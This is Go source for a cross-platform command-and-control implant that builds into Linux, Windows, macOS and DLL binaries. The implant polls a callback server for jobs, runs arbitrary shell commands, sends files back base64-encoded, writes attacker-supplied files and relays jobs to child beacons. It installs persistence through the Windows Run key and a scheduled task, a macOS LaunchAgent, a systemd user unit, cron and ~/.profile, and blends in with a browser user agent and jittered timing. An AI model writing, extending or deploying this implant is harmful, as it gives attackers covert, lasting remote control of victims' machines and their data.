// Command implant is the single beacon binary the Web Shell Manager and the C2
// Manager build per target. The same source compiles to:
//
//	GOOS=linux   GOARCH=amd64   → .elf
//	GOOS=windows GOARCH=amd64   → .exe
//	GOOS=windows GOARCH=amd64 -buildmode=c-shared → .dll
//	GOOS=darwin  GOARCH=arm64   → Mach-O
//
// Protocol v2 (beacon):
//
//	GET  <callback>/checkin?ctx=<host|user|os|arch|id>&id=<id>&key=<key>
//	     → {"ok":true,"id":N,"sleep":60,"jitter":20,"job":{"id":N,"kind":"exec|get_file|put_file|sleep|die","cmd":"...","path":"...","data":"<b64>"}}
//	POST <callback>/result  {"id","job","out","err"}   (X-Art-Sign: HMAC-SHA256 of the body)
//
// Job kinds: exec runs a shell command; get_file reads a file (base64 out);
// put_file writes the base64 data to path; sleep sets a new interval; die
// exits the beacon. Persistence is installed once (best effort): Windows Run
// key + logon scheduled task, Linux user systemd unit or cron entry, macOS
// LaunchAgent. -persist, -uninstall and -beacon are flags.
package main

import (
	"bytes"
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"math/big"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"time"
)

var (
	callback  = getenv("CALLBACK", "http://127.0.0.1:8443")
	// fallbackCallback is a second base URL tried when callback is unreachable
	// (e.g. a LAN address next to a tunnel URL, or the reverse), set with
	// FALLBACK_CALLBACK. Comma-separated list allowed.
	fallbackList = strings.Split(getenv("FALLBACK_CALLBACK", ""), ",")
	id           = getenv("IMPLANT_ID", "")
	key          = getenv("KEY", "s3cr3t")
	userAgent    = getenv("USER_AGENT", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Artex/1.0")
	sleep        = durationEnv("SLEEP", 60*time.Second)
	jitter       = 0 // percent, updated from the checkin response
	// relays: child beacon ids this implant pulls jobs for (set by the
	// relay_add / relay_del jobs; persisted to $HOME/.artex_relays).
	relays = []string{}
)

func getenv(name, def string) string {
	if v := strings.TrimSpace(os.Getenv(name)); v != "" {
		return v
	}
	return def
}

func durationEnv(name string, def time.Duration) time.Duration {
	if v := strings.TrimSpace(os.Getenv(name)); v != "" {
		if sec, err := strconv.Atoi(v); err == nil && sec > 0 {
			return time.Duration(sec) * time.Second
		}
	}
	return def
}

func relayFile() string {
	home, _ := os.UserHomeDir()
	return filepath.Join(home, ".artex_relays")
}

func loadRelays() {
	b, err := os.ReadFile(relayFile())
	if err != nil {
		return
	}
	for _, f := range strings.Fields(string(b)) {
		if f != "" {
			relays = append(relays, f)
		}
	}
}

func saveRelays() {
	_ = os.WriteFile(relayFile(), []byte(strings.Join(relays, string(rune(10)))), 0o600)
}

func addRelay(child string) {
	for _, r := range relays {
		if r == child {
			return
		}
	}
	relays = append(relays, child)
	saveRelays()
}

func delRelay(child string) {
	out := relays[:0]
	for _, r := range relays {
		if r != child {
			out = append(out, r)
		}
	}
	relays = out
	saveRelays()
}

// childCheckin makes a child beacon (behind this one) check in through the
// parent's own callback: the server queues the child's jobs, the parent pulls
// them at /relay/pull and executes them locally.
//
// The parent loop below calls /relay/pull every beacon tick; here the child
// simply posts its context as a checkin with its own id/key so the server
// records the checkin and hands jobs to the parent.
func relayPull() {
	if len(relays) == 0 {
		return
	}
	base := strings.TrimRight(callback, "/")
	u := base + "/relay/pull?id=" + url.QueryEscape(id) + "&key=" + url.QueryEscape(key)
	req, err := http.NewRequest(http.MethodGet, u, nil)
	if err != nil {
		return
	}
	req.Header.Set("User-Agent", userAgent)
	cl := &http.Client{Timeout: 20 * time.Second}
	resp, err := cl.Do(req)
	if err != nil {
		return
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	var pull struct {
		OK       bool `json:"ok"`
		Children []struct {
			ID  string `json:"id"`
			Job *job   `json:"job"`
		} `json:"children"`
	}
	if json.Unmarshal(raw, &pull) != nil || !pull.OK {
		return
	}
	for _, c := range pull.Children {
		if c.Job == nil {
			continue
		}
		out, errMsg, _ := runJob(c.Job)
		res := map[string]any{
			"parent": id, "key": key, "id": c.ID, "job": c.Job.ID,
			"out": base64.StdEncoding.EncodeToString([]byte(out)), "err": errMsg,
		}
		b, _ := json.Marshal(res)
		rq, err := http.NewRequest(http.MethodPost, base+"/relay/result", bytes.NewReader(b))
		if err != nil {
			continue
		}
		rq.Header.Set("Content-Type", "application/json")
		rq.Header.Set("User-Agent", userAgent)
		rq.Header.Set("X-Art-Sign", sign(b))
		rr, err := cl.Do(rq)
		if err == nil {
			io.Copy(io.Discard, rr.Body)
			rr.Body.Close()
		}
	}
}

// sign returns the HMAC-SHA256 hex digest of body with the shared key, sent as
// X-Art-Sign so the listener can tell its own implant from a replay.
func sign(body []byte) string {
	m := hmac.New(sha256.New, []byte(key))
	m.Write(body)
	return hex.EncodeToString(m.Sum(nil))
}

type job struct {
	ID   int64  `json:"id"`
	Kind string `json:"kind"`
	Cmd  string `json:"cmd"`
	Path string `json:"path"`
	Data string `json:"data"`
}

type checkinResp struct {
	OK     bool `json:"ok"`
	ID     int64 `json:"id"`
	Sleep  int  `json:"sleep"`
	Jitter int  `json:"jitter"`
	Job    *job `json:"job"`
}

type resultBody struct {
	ID  string `json:"id"`
	Job int64  `json:"job"`
	Out string `json:"out"`
	Err string `json:"err"`
}

// bases returns the callback bases to try: the active one first, then the
// fallback list (trimmed, non-empty).
func bases() []string {
	out := []string{callback}
	for _, b := range fallbackList {
		b = strings.TrimSpace(b)
		if b != "" && b != callback {
			out = append(out, b)
		}
	}
	return out
}

// post sends a result body to the first base that answers; on success the
// working base becomes the active callback (so the next checkin follows it).
func post(path string, body []byte) {
	for _, b := range bases() {
		req, err := http.NewRequest(http.MethodPost, strings.TrimRight(b, "/")+path, bytes.NewReader(body))
		if err != nil {
			continue
		}
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("User-Agent", userAgent)
		req.Header.Set("X-Art-Sign", sign(body))
		cl := &http.Client{Timeout: 20 * time.Second}
		resp, err := cl.Do(req)
		if err != nil {
			continue
		}
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
		callback = b
		return
	}
}

func checkin(ctx string) *checkinResp {
	for _, b := range bases() {
		u := strings.TrimRight(b, "/") + "/checkin?ctx=" + url.QueryEscape(ctx) + "&id=" + url.QueryEscape(id) + "&key=" + url.QueryEscape(key)
		req, err := http.NewRequest(http.MethodGet, u, nil)
		if err != nil {
			continue
		}
		req.Header.Set("User-Agent", userAgent)
		cl := &http.Client{Timeout: 20 * time.Second}
		resp, err := cl.Do(req)
		if err != nil {
			continue
		}
		raw, rerr := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
		resp.Body.Close()
		if rerr != nil {
			continue
		}
		var cr checkinResp
		if json.Unmarshal(raw, &cr) != nil {
			continue
		}
		if cr.OK != false {
			callback = b
		}
		return &cr
	}
	return nil
}

func hostCtx() string {
	h, _ := os.Hostname()
	u := ""
	if cu, err := user.Current(); err == nil {
		u = cu.Username
	}
	return h + "|" + u + "|" + runtime.GOOS + "|" + runtime.GOARCH + "|" + id
}

func runCmd(cmd string) (string, string) {
	var c *exec.Cmd
	if runtime.GOOS == "windows" {
		c = exec.Command("cmd.exe", "/c", cmd)
	} else {
		c = exec.Command("/bin/sh", "-c", cmd)
	}
	out, err := c.CombinedOutput()
	msg := ""
	if err != nil {
		msg = err.Error()
	}
	return string(out), msg
}

// runJob executes one typed job and returns (out, errMsg, die).
func runJob(j *job) (string, string, bool) {
	switch j.Kind {
	case "", "exec":
		out, errMsg := runCmd(j.Cmd)
		return out, errMsg, false
	case "get_file":
		b, err := os.ReadFile(j.Path)
		if err != nil {
			return "", err.Error(), false
		}
		return base64.StdEncoding.EncodeToString(b), "", false
	case "put_file":
		raw, err := base64.StdEncoding.DecodeString(j.Data)
		if err != nil {
			return "", "bad base64: " + err.Error(), false
		}
		if dir := filepath.Dir(j.Path); dir != "." && dir != "" {
			_ = os.MkdirAll(dir, 0o755)
		}
		if err := os.WriteFile(j.Path, raw, 0o644); err != nil {
			return "", err.Error(), false
		}
		return fmt.Sprintf("ok %d bytes", len(raw)), "", false
	case "sleep":
		if sec, err := strconv.Atoi(strings.TrimSpace(j.Cmd)); err == nil && sec > 0 {
			sleep = time.Duration(sec) * time.Second
			return fmt.Sprintf("sleep set to %ds", sec), "", false
		}
		return "", "sleep: bad seconds", false
	case "die":
		return "bye", "", true
	case "relay_add":
		if c := strings.TrimSpace(j.Cmd); c != "" {
			addRelay(c)
			return "relay added " + c, "", false
		}
		return "", "relay_add: child id required", false
	case "relay_del":
		if c := strings.TrimSpace(j.Cmd); c != "" {
			delRelay(c)
			return "relay removed " + c, "", false
		}
		relays = nil
		saveRelays()
		return "relays cleared", "", false
	}
	return "", "unknown job kind " + j.Kind, false
}

// persist installs a startup entry for the running binary (best effort).
func persist() {
	exe, err := os.Executable()
	if err != nil {
		return
	}
	switch runtime.GOOS {
	case "windows":
		// HKCU Run key (no admin needed) + a logon scheduled task.
		_ = exec.Command("reg", "add", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`,
			"/v", "artex_implant", "/t", "REG_SZ", "/d", exe+" -beacon", "/f").Run()
		_ = exec.Command("schtasks", "/Create", "/F", "/SC", "ONLOGON", "/TN", "artex_implant",
			"/TR", exe+" -beacon").Run()
	case "darwin":
		home, _ := os.UserHomeDir()
		dir := filepath.Join(home, "Library", "LaunchAgents")
		_ = os.MkdirAll(dir, 0o755)
		plist := filepath.Join(dir, "com.artex.implant.plist")
		_ = os.WriteFile(plist, []byte(fmt.Sprintf(`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict><key>Label</key><string>com.artex.implant</string>
<key>ProgramArguments</key><array><string>%s</string><string>-beacon</string></array>
<key>RunAtLoad</key><true/></dict></plist>`, exe)), 0o644)
		_ = exec.Command("launchctl", "load", plist).Run()
	default:
		home, _ := os.UserHomeDir()
		if home == "" {
			return
		}
		// User systemd unit when available, else a cron entry and ~/.profile line.
		unitDir := filepath.Join(home, ".config", "systemd", "user")
		if err := os.MkdirAll(unitDir, 0o755); err == nil {
			unit := filepath.Join(unitDir, "artex-implant.service")
			_ = os.WriteFile(unit, []byte(fmt.Sprintf(`[Unit]
Description=artex implant
[Service]
Type=simple
ExecStart=%s -beacon
Restart=always
[Install]
WantedBy=default.target
`, exe)), 0o644)
			_ = exec.Command("systemctl", "--user", "enable", "--now", "artex-implant").Run()
		}
		if _, err := exec.LookPath("crontab"); err == nil {
			out, _ := exec.Command("crontab", "-l").Output()
			line := fmt.Sprintf("@reboot %s -beacon", exe)
			if !strings.Contains(string(out), line) {
				in := strings.TrimSpace(string(out))
				if in != "" {
					in += "\n"
				}
				in += line + "\n"
				c := exec.Command("crontab", "-")
				c.Stdin = strings.NewReader(in)
				_ = c.Run()
			}
		}
		profile := filepath.Join(home, ".profile")
		if b, err := os.ReadFile(profile); err == nil && !strings.Contains(string(b), "artex-implant") {
			f, err := os.OpenFile(profile, os.O_APPEND|os.O_WRONLY, 0o644)
			if err == nil {
				_, _ = f.WriteString("\n(" + exe + " -beacon &)\n")
				f.Close()
			}
		}
	}
}

// uninstall removes the startup entries persist installed.
func uninstall() {
	switch runtime.GOOS {
	case "windows":
		_ = exec.Command("reg", "delete", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, "/v", "artex_implant", "/f").Run()
		_ = exec.Command("schtasks", "/Delete", "/F", "/TN", "artex_implant").Run()
	case "darwin":
		home, _ := os.UserHomeDir()
		plist := filepath.Join(home, "Library", "LaunchAgents", "com.artex.implant.plist")
		_ = exec.Command("launchctl", "unload", plist).Run()
		_ = os.Remove(plist)
	default:
		home, _ := os.UserHomeDir()
		if home == "" {
			return
		}
		_ = exec.Command("systemctl", "--user", "disable", "--now", "artex-implant").Run()
		_ = os.Remove(filepath.Join(home, ".config", "systemd", "user", "artex-implant.service"))
		if _, err := exec.LookPath("crontab"); err == nil {
			out, _ := exec.Command("crontab", "-l").Output()
			var keep []string
			for _, l := range strings.Split(string(out), "\n") {
				if strings.TrimSpace(l) != "" && !strings.Contains(l, "artex-implant") && !strings.Contains(l, "-beacon") {
					keep = append(keep, l)
				}
			}
			c := exec.Command("crontab", "-")
			c.Stdin = strings.NewReader(strings.Join(keep, "\n") + "\n")
			_ = c.Run()
		}
	}
}

// dllMain is the exported entry point the c-shared build exposes.
func dllMain() {
	go beacon()
}

func main() {
	loadRelays()
	beaconOnce := false
	doPersist := false
	doUninstall := false
	for _, a := range os.Args[1:] {
		switch a {
		case "-beacon":
			beaconOnce = true
		case "-persist":
			doPersist = true
		case "-uninstall":
			doUninstall = true
		}
	}
	if doUninstall {
		uninstall()
		return
	}
	if doPersist {
		persist()
	}
	if beaconOnce {
		go beacon()
	}
	beacon()
}

// jittered returns wait +/- jitter percent.
func jittered(wait time.Duration, pct int) time.Duration {
	if pct <= 0 {
		return wait
	}
	if pct > 90 {
		pct = 90
	}
	span := int64(wait) * int64(pct) / 100
	if span <= 0 {
		return wait
	}
	n, err := rand.Int(rand.Reader, big.NewInt(2*span+1))
	if err != nil {
		return wait
	}
	return time.Duration(int64(wait) - span + n.Int64())
}

func beacon() {
	fails := 0
	for {
		cr := checkin(hostCtx())
		wait := sleep
		if cr == nil {
			fails++
			// short exponential backoff on a dead link: 15s, 30s, 60s cap
			back := time.Duration(15*fails) * time.Second
			if back > 60*time.Second {
				back = 60 * time.Second
			}
			if back < wait {
				time.Sleep(back)
				continue
			}
		} else {
			fails = 0
		}
		relayPull()
		if cr != nil {
			if cr.Sleep > 0 {
				wait = time.Duration(cr.Sleep) * time.Second
			}
			if cr.Jitter >= 0 {
				jitter = cr.Jitter
			}
			if cr.Job != nil {
				out, errMsg, die := runJob(cr.Job)
				b, _ := json.Marshal(resultBody{
					ID:  id,
					Job: cr.Job.ID,
					Out: base64.StdEncoding.EncodeToString([]byte(out)),
					Err: errMsg,
				})
				post("/result", b)
				if die {
					// Remove the startup entry so the host stays clean, then exit.
					uninstall()
					os.Exit(0)
				}
			}
		}
		time.Sleep(jittered(wait, jitter))
	}
}
